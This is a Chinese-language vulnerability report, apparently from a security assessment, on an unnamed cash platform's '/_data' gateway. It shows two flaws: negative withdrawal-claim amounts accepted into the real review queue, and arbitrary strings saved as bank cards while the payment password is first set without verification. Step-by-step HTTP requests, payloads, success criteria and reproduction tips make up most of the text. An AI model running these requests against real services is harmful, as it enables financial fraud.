# /_data 网关两处资金前置闸缺失（负值申领 + 任意卡号落库/密码首设）

> 原始 vuln_class：参数校验缺失 / 业务逻辑缺陷（资金申领金额未校验下界）。归到 auth-bypass 是因为两处都是「前置校验闸被绕过」，共同构成资金下发前置链。

## 一、前置条件
- 一个 `user_type=2` 的**零成本自助注册**账号（本族注册链：`POST /_data/member/user/tryregister` 取匿名会话 →
  `GET /_data/captcha/captcha/json?sitekey=<站点key>` 拿 `puzzle_strength` → 本地 sha256 PoW 解出 forValidate →
  `GET /_data/captcha/captcha/check?q=<fv>` 得 `status:1` → `POST /_data/member/user/register`，
  基线 `get-balance` 四桶全 0.000，`user-detail` pay=0/set_security=0/tel_valid=0）。
- 信道：`/_data` 网关信封。四头必带 `rType: 2` / `tpl: 1` / `qnwebver: 3.12.0` / `Webver: 4.16.0`；
  body 为 `{"t":<ms>,"s":"<SHA1 签名>","d":"<AES-192-CBC PKCS7 密文>","k":"<RSA 包装的 aeskey>"}`。
- 直连（`curl --noproxy '*'`）；单线程间隔 ≥10s。

## 二、缺陷 A：申领金额未校验下界（负值落库进真实审核队列）

### 命中
```http
POST /_data/salary/salary/apply
Host: <target>
rType: 2 / tpl: 1 / qnwebver: 3.12.0 / Webver: 4.16.0
Content-Type: application/json;charset=UTF-8
Cookie: _U=<自有会话>

{"t":<ms>,"s":"<sign>","d":"<AES 密文>","k":"<RSA key>"}
```
其中 `d` 解密后为：
```json
{"activity_id":253,"apply_amount":-1,"apply_content":"<活动名>","from_device":2}
```
→ `200`，解密响应 `{"errcode":0,"errmsg":"ok"}`

紧接着 `POST /_data/salary/salary/apply-list {"status":"","type":"","count":10,"page":0}`：

```json
{"errcode":0,"data":[{"id":1835091,"activity_id":253,"amount":"-1.000","status":"待审核",
 "order_num":"SQ261109...","platform_type":"现金网","title":"<活动名>"}, ...]}
```

即**负数金额被原样落库并进入真实审核队列**（同批其它单在后续回读中由「待审核」变为「申请失败」，证明落库单会被真实处理）。

### 同端点对照（证明不是整块校验缺失，而是区间补集漏判）

| 输入 | 结果 |
|---|---|
| `apply_amount=0.5` | `ec=1`「申请金额必须是整数。」 |
| `apply_amount="9999999"`（字符串，上限 8888） | `ec=164055`「金额已超过最大申请金额：8888元」（类型混淆不成立） |
| `apply_amount=288880`（上限 28888） | `ec=164055` |
| `apply_amount=28888`（=上限） | `ec=0` 落库 `amount="28888.000"` |
| `apply_amount=1000`（活动 `limit_amount_type=2` 固定档 10） | `ec=0`，落库被**服务端强制覆盖**为 `"10.000"`（固定档忽略客户端金额） |
| 已有在审单的同活动 | `ec=164015` 业务互斥 |
| 编造 `activity_id=999999` | `ec=164022`「您申请的活动不存在」 |
| 不带 Cookie | `14001` 登录超时 |

## 三、缺陷 B：任意字符串卡号落库 + 同请求首设提现密码

```http
POST /_data/bank/bank/add-crypto-card
Cookie: _U=<自有会话>
Content-Type: application/json;charset=UTF-8

{"card_name":"<任意姓名>","bank_type":4,"card":"<任意非数字字符串>","pay_code":"<4 位>"}
```
→ `{"errcode":0,"errmsg":"添加成功!","data":""}`

```http
GET /_data/bank/bank/my-bank-card
```
→ 新卡真实落库：
```json
{"id":"235614","member_id":"636963","name":"陈**试","card":"<原样非数字串>",
 "bank_name":"中国银行","bt_id":"4","card_type":"0",
 "min_withdraw":"10","max_withdraw":"500000","status":"1"}
```
`GET /_data/bank/bank/my-crypto-card` → `ec=2`「没有虚拟钱包数据」，
证明落的是**普通银行卡表**（`card_type=0`）而非虚拟钱包表，即一个非数字串被当真实银行卡。

**同一请求同时完成支付密码首设**：`GET /_data/member/account/user-detail` → `pay: 0→1`
（`user_type` 仍 2、`set_security=0`、`tel_valid=0`）——无旧密码、无短信/验证码、无实名比对。

首设后不可重置：再次 `add-crypto-card` 换卡+换码 → `{"errcode":16010,"errmsg":"您已经设置了支付密码,请勿重复提交"}`；
未产生第二张卡；提现用新码 `16013`、旧码仍有效。

### 影响链：伪造卡已进入提现可用集合
```http
POST /_data/withdraw/withdraw/withdraw
{"card_id":"235614","fund":10,"type":1,"pay_code":"<首设码>"}
```
→ `16116`（限额/余额侧），说明**卡/归属/密码三层全过**；唯一剩余限制是 `allow_withdraw=0`（账户无余额）。

## 四、判据汇总
- 负值申领成立：`errcode=0` + 响应体解密 ok + `apply-list` 出现 `amount="-1.000"` 的新单。
- 任意卡落库成立：`add-crypto-card` 返 `errcode:0`「添加成功!」+ `my-bank-card` 回读该串 + `my-crypto-card` 为 ec=2（区分卡表）。
- 密码首设成立：`user-detail` 的 `pay` 由 0 翻 1，且同账号 `set_security`/`tel_valid` 仍为 0。

## 五、影响边界（不夸大）
- 仅证明「负值申领单可被受理落库」，**未证明审核通过后按负值记账**（未取得上分/扣款流水）。
- 仅证明「伪造卡 + 自设密码可达限额层」，**未证明可实际出款**（`allow_withdraw=0`）。
- 未测跨账号写卡（他人卡表）。

## 六、失败时的常见原因
1. **信封算错**：`t`/`s` 与 body 不匹配 → 直接 14001/签名错，看不到业务层。
2. **缺四头**（`rType`/`tpl`/`qnwebver`/`Webver`）→ 网关层拒绝。
3. **未绑卡就发 apply** → 前置回 `24003`「需先绑定银行卡」（这正是先用缺陷 B 造卡的原因）。
4. **请求过密** → 该站对单会话敏感，间隔拉到 ≥10s。
5. **活动 ID 与 `limit_amount_type` 不匹配** → 固定档会覆盖你提交的金额，误判为"金额被修正=有校验"。